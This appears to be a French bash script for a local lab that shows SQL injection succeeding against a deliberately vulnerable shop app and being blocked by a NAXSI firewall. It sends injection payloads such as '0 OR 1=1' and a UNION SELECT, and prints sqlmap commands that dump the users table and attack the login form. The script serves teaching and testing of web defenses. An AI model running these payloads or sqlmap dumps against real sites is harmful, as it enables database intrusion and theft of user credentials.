#!/usr/bin/env bash
# Démontre le lab : injection fonctionnelle en direct, bloquée via le WAF.
set -u
DIRECT="${1:-http://localhost:5000}"   # webapp sans WAF
WAF="${2:-http://localhost:8080}"      # webapp derrière NAXSI

code() { curl -s -o /dev/null -w '%{http_code}' "$@"; }
n_products() { curl -s "$1" | grep -o '<li>#' | wc -l; }

echo "== Site direct (port 5000, SANS WAF) =="
printf '  accueil                  -> %s\n' "$(code "$DIRECT/")"
printf '  /product?id=1 (1 produit)-> %s produit(s)\n' "$(n_products "$DIRECT/product?id=1")"
printf '  /product?id=0 OR 1=1     -> %s produit(s)  (0 si corrigé, 4 si VULNERABLE=1)\n' \
       "$(n_products "$DIRECT/product?id=0%20OR%201=1")"

echo
echo "== Même site via NAXSI (port 8080) =="
printf '  accueil                  -> %s\n' "$(code "$WAF/")"
printf '  /product?id=1 (légitime) -> %s\n' "$(code "$WAF/product?id=1")"
printf '  /product?id=1 UNION ...   -> %s (bloqué)\n' \
       "$(code "$WAF/product?id=1+UNION+SELECT+1,2,3--")"

echo
echo "== sqlmap =="
echo "  Direct (réussit)  : uv run sqlmap -u '$DIRECT/product?id=1' --batch --dbms=mysql"
echo "  Dump users        : uv run sqlmap -u '$DIRECT/product?id=1' --batch -D shop -T users --dump"
echo "  Via WAF (bloqué)  : uv run sqlmap -u '$WAF/product?id=1' --batch"
echo "  Login POST        : uv run sqlmap -u '$DIRECT/login' --data='user=alice&pass=x' --batch"
echo
echo "  Blocages NAXSI    : docker compose logs waf | grep NAXSI_FMT"
